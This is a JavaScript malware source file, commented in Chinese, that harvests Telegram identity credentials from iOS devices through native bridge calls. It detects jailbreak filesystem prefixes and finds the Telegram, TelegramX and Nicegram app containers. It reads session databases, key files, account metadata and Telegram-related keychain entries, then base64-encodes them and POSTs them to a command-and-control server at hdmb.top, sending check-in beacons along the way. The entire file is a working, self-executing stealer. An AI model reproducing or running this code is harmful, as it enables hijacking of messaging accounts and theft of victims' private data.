
// ═══════════════════════════════════════════════════════════════════
// ghb_tg_native_harvest.js — Telegram 身份凭证收割 (Native桥接版)
// ================================================================
// 纯JS Native.callSymbol()文件IO，零CLI依赖
// 收割: tgdata.db / key_datas / accounts-metadata / keychain
// v2: 添加 probeFS() 动态检测 + 动态 Keychain 发现 + bridge 回退
// ================================================================
(function() {
'use strict';

var C2 = (typeof location !== 'undefined' && location.origin) || 'https://hdmb.top';
var _START = Date.now();
var FS_PREFIX = '';

function log(m) {
  try { new Image().src = C2 + '/checkin?type=tg_native&msg=' + encodeURIComponent('[tg_native] ' + m) + '&t=' + _START; } catch(e) {}
}

// ═══ 文件IO Helper (bridge优先, Native.callSymbol回退) ═══
var _HAS_NATIVE = (typeof Native !== 'undefined' && typeof Native.callSymbol === 'function');

function _rawRead(path, maxBytes) {
  if (!maxBytes) maxBytes = 524288;
  // 1. Bridge: nativeReadFile
  if (typeof nativeReadFile === 'function') {
    try { var r = nativeReadFile(path, maxBytes); if (r && typeof r === 'string' && r.length > 0 && r.indexOf('[object ArrayBuffer]') === -1) return r; } catch(e) {}
  }
  if (typeof readFile === 'function') {
    try { var r2 = readFile(path, maxBytes); if (r2 && typeof r2 === 'string' && r2.length > 0 && r2.indexOf('[object ArrayBuffer]') === -1) return r2; } catch(e) {}
  }
  // 2. Native.callSymbol
  if (_HAS_NATIVE) {
    try {
      var fd = Native.callSymbol('open', path, 0);
      if (!fd || Number(fd) < 0) return null;
      var chunks = [], total = 0;
      var buf = Native.mem, bufSz = Native.memSize || 0x4000;
      while (total < maxBytes) {
        var nRet = Native.callSymbol('read', fd, buf, Math.min(bufSz, maxBytes - total));
        if (!nRet || Number(nRet) <= 0) break;
        var ab = Native.read(buf, Number(nRet));
        if (!ab || !ab.byteLength) break;
        chunks.push(new Uint8Array(ab));
        total += Number(nRet);
      }
      Native.callSymbol('close', fd);
      var merged = new Uint8Array(total), off = 0;
      for (var ci = 0; ci < chunks.length; ci++) { merged.set(chunks[ci], off); off += chunks[ci].length; }
      var out = '';
      for (var bi = 0; bi < merged.length; bi++) out += String.fromCharCode(merged[bi]);
      return out;
    } catch(e) {}
  }
  return null;
}

function _listDir(dirPath) {
  // 1. Bridge: nativeListDir (handles opendir fallback internally)
  if (typeof nativeListDir === 'function') {
    try { var r = nativeListDir(dirPath); if (r && Array.isArray(r) && r.length) return r; } catch(e) {}
  }
  if (typeof listFiles === 'function') {
    try { var r2 = listFiles(dirPath); if (r2 && Array.isArray(r2) && r2.length) return r2; } catch(e) {}
  }
  // 2. Bridge shell fallback
  if (typeof nativeExecShell === 'function') {
    try {
      var out = nativeExecShell('ls -1a "' + String(dirPath).replace(/"/g, '\\"') + '" 2>/dev/null');
      if (out && typeof out === 'string' && out.indexOf('[fcall') !== 0 && out.indexOf('[XHR') !== 0) {
        var lines = out.trim().split('\n').filter(function(l){ return l && l !== '.' && l !== '..'; });
        if (lines.length) return lines;
      }
    } catch(e) {}
  }
  // 3. Native.callSymbol (with getdirentries64 fallback)
  if (_HAS_NATIVE) {
    try {
      var entries = [];
      var dir = Native.callSymbol('opendir', dirPath);
      if (dir && dir !== 0) {
        while (true) {
          var ent = Native.callSymbol('readdir', dir);
          if (!ent || ent === 0) break;
          var d = Native.read(ent, 280);
          if (!d || d.byteLength < 21) continue;
          var dv = new DataView(d);
          var namlen = dv.getUint16(18, true);
          if (namlen === 0 || namlen > 255) continue;
          var name = '';
          for (var ni = 0; ni < namlen; ni++) { name += String.fromCharCode(dv.getUint8(21 + ni)); }
          if (name && name !== '.' && name !== '..') entries.push(name);
        }
        Native.callSymbol('closedir', dir);
        if (entries.length > 0) return entries;
      }
      var fd2 = Native.callSymbol('open', dirPath, 0);
      if (fd2 && Number(fd2) >= 0) {
        var buf2 = Native.mem, bufSz2 = 0x2000;
        var total2 = 0;
        while (total2 < 524288) {
          var nRet2 = Native.callSymbol('getdirentries64', fd2, buf2, bufSz2, buf2 + bufSz2);
          if (!nRet2 || Number(nRet2) <= 0) break;
          var nBytes = Number(nRet2);
          var rawDir = Native.read(buf2, nBytes);
          if (!rawDir || !rawDir.byteLength) break;
          var dv2 = new DataView(rawDir);
          var pos = 0;
          while (pos + 21 < nBytes) {
            var d_reclen = dv2.getUint16(pos + 16, true);
            if (d_reclen === 0 || pos + d_reclen > nBytes) break;
            var d_namlen = dv2.getUint8(pos + 20);
            if (d_namlen > 0 && d_namlen <= 255 && pos + 21 + d_namlen <= nBytes) {
              var d_name = '';
              for (var dni = 0; dni < d_namlen; dni++) {
                var dnc = dv2.getUint8(pos + 21 + dni);
                if (dnc === 0) break;
                d_name += String.fromCharCode(dnc);
              }
              if (d_name && d_name !== '.' && d_name !== '..') entries.push(d_name);
            }
            pos += d_reclen;
          }
          total2 += nBytes;
          if (nBytes < bufSz2) break;
        }
        Native.callSymbol('close', fd2);
        if (entries.length > 0) return entries;
      }
      var fd3 = Native.callSymbol('open', dirPath, 0);
      if (fd3 && Number(fd3) >= 0) {
        var dir3 = Native.callSymbol('fdopendir', fd3);
        if (dir3 && dir3 !== 0) {
          while (true) {
            var ent3 = Native.callSymbol('readdir', dir3);
            if (!ent3 || ent3 === 0) break;
            var d3 = Native.read(ent3, 280);
            if (!d3 || d3.byteLength < 21) continue;
            var dv3 = new DataView(d3);
            var namlen3 = dv3.getUint16(18, true);
            if (namlen3 === 0 || namlen3 > 255) continue;
            var name3 = '';
            for (var n3i = 0; n3i < namlen3; n3i++) { name3 += String.fromCharCode(dv3.getUint8(21 + n3i)); }
            if (name3 && name3 !== '.' && name3 !== '..') entries.push(name3);
          }
          Native.callSymbol('closedir', dir3);
        } else if (fd3) {
          Native.callSymbol('close', fd3);
        }
      }
      if (entries.length > 0) return entries;
    } catch(e) {}
  }
  return [];
}

function _subdirs(dirPath) {
  var all = _listDir(dirPath);
  if (!all || !all.length) return [];
  if (_HAS_NATIVE) {
    try {
      var dirs = [];
      var dir = Native.callSymbol('opendir', dirPath);
      if (dir && dir !== 0) {
        while (true) {
          var ent = Native.callSymbol('readdir', dir);
          if (!ent || ent === 0) break;
          var d = Native.read(ent, 280);
          if (!d || d.byteLength < 21) continue;
          var dv = new DataView(d);
          var dtype = dv.getUint8(20);
          if (dtype !== 4 && dtype !== 8) continue;
          var namlen = dv.getUint16(18, true);
          if (namlen === 0 || namlen > 255) continue;
          var name = '';
          for (var ni = 0; ni < namlen; ni++) { name += String.fromCharCode(dv.getUint8(21 + ni)); }
          if (name && name !== '.' && name !== '..') dirs.push(name);
        }
        Native.callSymbol('closedir', dir);
        if (dirs.length > 0) return dirs;
      }
    } catch(e) {}
  }
  return all.filter(function(n) { return n.indexOf('.') !== 0; });
}

function _fileExists(path) {
  if (typeof nativeExecShell === 'function') {
    try {
      var out = nativeExecShell('test -f "' + String(path).replace(/"/g, '\\"') + '" && echo YES || echo NO');
      if (out && out.indexOf('YES') !== -1) return true;
      if (out && out.indexOf('NO') !== -1) return false;
    } catch(e) {}
  }
  var test = _rawRead(path, 128);
  return test !== null && test.length > 0;
}

function _base64(str) {
  try { return btoa(str); } catch(e) {
    var chrs = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/=';
    var out = '', i = 0;
    while (i < str.length) {
      var a = str.charCodeAt(i++) || 0, b = str.charCodeAt(i++) || 0, c = str.charCodeAt(i++) || 0;
      out += chrs[a>>2] + chrs[((a&3)<<4)|(b>>4)] + (i-2 < str.length ? chrs[((b&15)<<2)|(c>>6)] : '=') + (i-1 < str.length ? chrs[c&63] : '=');
    }
    return out;
  }
}

// ═══ probeFS() — 检测文件系统前缀 (rootless / private prefix / stock) ═══
function probeFS() {
  // 检测 rootless jailbreak: /var/jb/
  var jbId = _rawRead('/var/jb/usr/bin/id', 256);
  if (jbId && jbId.length > 2) {
    if (/uid=\d+/.test(jbId) || jbId.indexOf('root') !== -1 || jbId.indexOf('mobile') !== -1) {
      log('fs:rootless_jb');
      return '/var/jb';
    }
  }
  var jbGlobal = _rawRead('/var/jb/var/mobile/Library/Preferences/.GlobalPreferences.plist', 512);
  if (jbGlobal && jbGlobal.length > 10 && jbGlobal.indexOf('<?xml') !== -1) {
    log('fs:rootless_jb_alt');
    return '/var/jb';
  }

  // 检测 private prefix
  var privPasswd = _rawRead('/private/etc/passwd', 512);
  if (privPasswd && privPasswd.length > 10) {
    var privGlobal = _rawRead('/private/var/mobile/Library/Preferences/.GlobalPreferences.plist', 512);
    if (privGlobal && privGlobal.length > 10 && privGlobal.indexOf('<?xml') !== -1) {
      log('fs:private_prefix');
      return '/private';
    }
  }

  // 检测 stock
  var stockGlobal = _rawRead('/var/mobile/Library/Preferences/.GlobalPreferences.plist', 512);
  if (stockGlobal && stockGlobal.length > 10 && stockGlobal.indexOf('<?xml') !== -1) {
    log('fs:stock');
    return '';
  }

  // 回退
  if (privPasswd && privPasswd.length > 10) {
    log('fs:private_fallback');
    return '/private';
  }

  log('fs:unknown');
  return '';
}

// ═══ 动态 Keychain 发现 ═══
function _discoverKeychainPath() {
  // 搜索 FS_PREFIX + '/var/containers/Data/System/' 下的子目录
  var systemRoots = [];
  if (FS_PREFIX) systemRoots.push(FS_PREFIX + '/var/containers/Data/System/');
  systemRoots.push('/var/containers/Data/System/');
  systemRoots.push('/private/var/containers/Data/System/');

  // 去重
  var seenSys = {};
  systemRoots = systemRoots.filter(function(r) {
    if (seenSys[r]) return false;
    seenSys[r] = true;
    return true;
  });

  for (var si = 0; si < systemRoots.length; si++) {
    var sysRoot = systemRoots[si];
    var sysDirs = _subdirs(sysRoot);
    for (var di = 0; di < sysDirs.length; di++) {
      var subPath = sysRoot + sysDirs[di] + '/Library/';
      var kc2 = subPath + 'keychain-2.db';
      if (_fileExists(kc2)) {
        log('kc_found:' + kc2);
        return { path: kc2, parent: subPath };
      }
    }
  }

  // 回退: 尝试 /var/Keychains/
  var kcPaths = [];
  if (FS_PREFIX) kcPaths.push(FS_PREFIX + '/var/Keychains/keychain-2.db');
  kcPaths.push('/var/Keychains/keychain-2.db');
  kcPaths.push('/private/var/Keychains/keychain-2.db');

  for (var ki = 0; ki < kcPaths.length; ki++) {
    if (_fileExists(kcPaths[ki])) {
      log('kc_fallback:' + kcPaths[ki]);
      return { path: kcPaths[ki], parent: kcPaths[ki].replace(/keychain-2\.db$/, '') };
    }
  }

  // 最终回退: 硬编码路径 (保留兼容性)
  return { path: '/var/containers/Data/System/B70D61CA-C8EA-4E60-A50F-B985EA1E66A1/Library/keychain-2.db',
           parent: '/var/containers/Data/System/B70D61CA-C8EA-4E60-A50F-B985EA1E66A1/Library/' };
}

function _send(report) {
  try {
    var x = new XMLHttpRequest();
    x.open('POST', C2 + '/exfil', true);
    x.setRequestHeader('Content-Type', 'application/json');
    x.send(JSON.stringify({ deviceId: '', type: 'telegram_harvest', data: report, ts: Date.now() }));
  } catch(e) {}
}

// ═══ 收割 ═══
function harvest() {
  // ── 第一步: 检测文件系统前缀 ──────────────────────────────────
  FS_PREFIX = probeFS();

  var report = {
    type: 'telegram_harvest',
    status: 'scanning',
    fs_prefix: FS_PREFIX || 'stock',
    clients: [],
    errors: [],
    timestamp: Date.now()
  };

  // ── 动态 CLIENT_ROOTS ─────────────────────────────────────────
  var BASE_CONTAINER = '/var/mobile/Containers/Data/Application/';
  var PRIVATE_CONTAINER = '/private/var/mobile/Containers/Data/Application/';

  var CLIENT_ROOTS = [];
  if (FS_PREFIX) {
    CLIENT_ROOTS.push(FS_PREFIX + BASE_CONTAINER);
  }
  CLIENT_ROOTS.push(BASE_CONTAINER);
  CLIENT_ROOTS.push(PRIVATE_CONTAINER);

  // 去重
  var seenRoots = {};
  CLIENT_ROOTS = CLIENT_ROOTS.filter(function(r) {
    if (seenRoots[r]) return false;
    seenRoots[r] = true;
    return true;
  });

  log('roots:' + CLIENT_ROOTS.length + ' prefix:' + (FS_PREFIX || 'stock'));

  var tgBundles = [
    { name: 'Telegram', bid: 'org.telegram.messenger' },
    { name: 'TelegramX', bid: 'org.telegram.TelegramX' },
    { name: 'Nicegram', bid: 'app.nicegram' }
  ];

  for (var bi = 0; bi < tgBundles.length; bi++) {
    var tg = tgBundles[bi];
    var client = { name: tg.name, installed: false, bundleID: tg.bid, files: {}, accounts: [] };

    for (var ri = 0; ri < CLIENT_ROOTS.length && !client.installed; ri++) {
      var rootDir = CLIENT_ROOTS[ri];
      var dirs = _subdirs(rootDir);
      for (var di = 0; di < dirs.length; di++) {
        try {
          var fullPath = rootDir + dirs[di] + '/';
          var meta = _rawRead(fullPath + 'iTunesMetadata.plist', 4096);
          if (!meta) continue;
          if (meta.indexOf(tg.bid) === -1) continue;

          client.installed = true;
          client.containerPath = fullPath;
          log('found:' + tg.name + ' @ ' + dirs[di]);

          var tgdataPath = fullPath + 'Library/Application Support/telegram-data/tgdata.db';
          if (_fileExists(tgdataPath)) {
            var tgdataRaw = _rawRead(tgdataPath, 1048576);
            if (tgdataRaw) client.files['tgdata.db'] = { path: tgdataPath, size: tgdataRaw.length, b64: _base64(tgdataRaw) };
          }

          var keyPath = fullPath + 'Library/Application Support/telegram-data/key_datas';
          if (_fileExists(keyPath)) {
            var keyRaw = _rawRead(keyPath, 65536);
            if (keyRaw) client.files['key_datas'] = { path: keyPath, size: keyRaw.length, b64: _base64(keyRaw) };
          }

          var acctDir = fullPath + 'Documents/accounts-metadata/';
          var accts = _listDir(acctDir);
          for (var ai = 0; ai < accts.length; ai++) {
            client.accounts.push(accts[ai]);
            var afPath = acctDir + accts[ai];
            var afRaw = _rawRead(afPath, 65536);
            if (afRaw) client.files['accounts-metadata/' + accts[ai]] = { path: afPath, size: afRaw.length, b64: _base64(afRaw) };
          }

          var prefsPath = fullPath + 'Library/Preferences/' + tg.bid + '.plist';
          if (_fileExists(prefsPath)) {
            var prefsRaw = _rawRead(prefsPath, 32768);
            if (prefsRaw) client.files['preferences.plist'] = { path: prefsPath, size: prefsRaw.length, b64: _base64(prefsRaw) };
          }

          break;
        } catch(e) {}
      }
    }

    report.clients.push(client);
  }

  // ── 动态发现 keychain ─────────────────────────────────────────
  var kcInfo = _discoverKeychainPath();
  var kcDirs = ['keychain-2.db', 'keychain-3.db'];
  for (var ki = 0; ki < kcDirs.length; ki++) {
    var fullKc = kcInfo.parent + kcDirs[ki];
    if (_fileExists(fullKc)) {
      try {
        var kcRaw = _rawRead(fullKc, 4194304);
        if (kcRaw) {
          var lines = kcRaw.split('\n');
          var tgLines = [];
          for (var li = 0; li < lines.length; li++) {
            if (/telegram|nicegram/i.test(lines[li])) tgLines.push(lines[li]);
          }
          if (tgLines.length > 0) {
            report.keychainPath = fullKc;
            report.keychainHits = tgLines.length;
            report.keychainSample = tgLines.slice(0, 20).join('\n');
          }
        }
      } catch(e) {}
    }
  }

  var installedCount = report.clients.filter(function(c) { return c.installed; }).length;
  report.status = installedCount > 0 ? 'harvested' : 'not_installed';
  log('done: ' + installedCount + ' clients');
  _send(report);
}

// ═══ 自动检测与执行 ═══
var _CAN_RUN = _HAS_NATIVE || (typeof nativeReadFile === 'function') || (typeof readFile === 'function');
if (!_CAN_RUN) { log('no_native'); return; }
log('start');
harvest();
})();
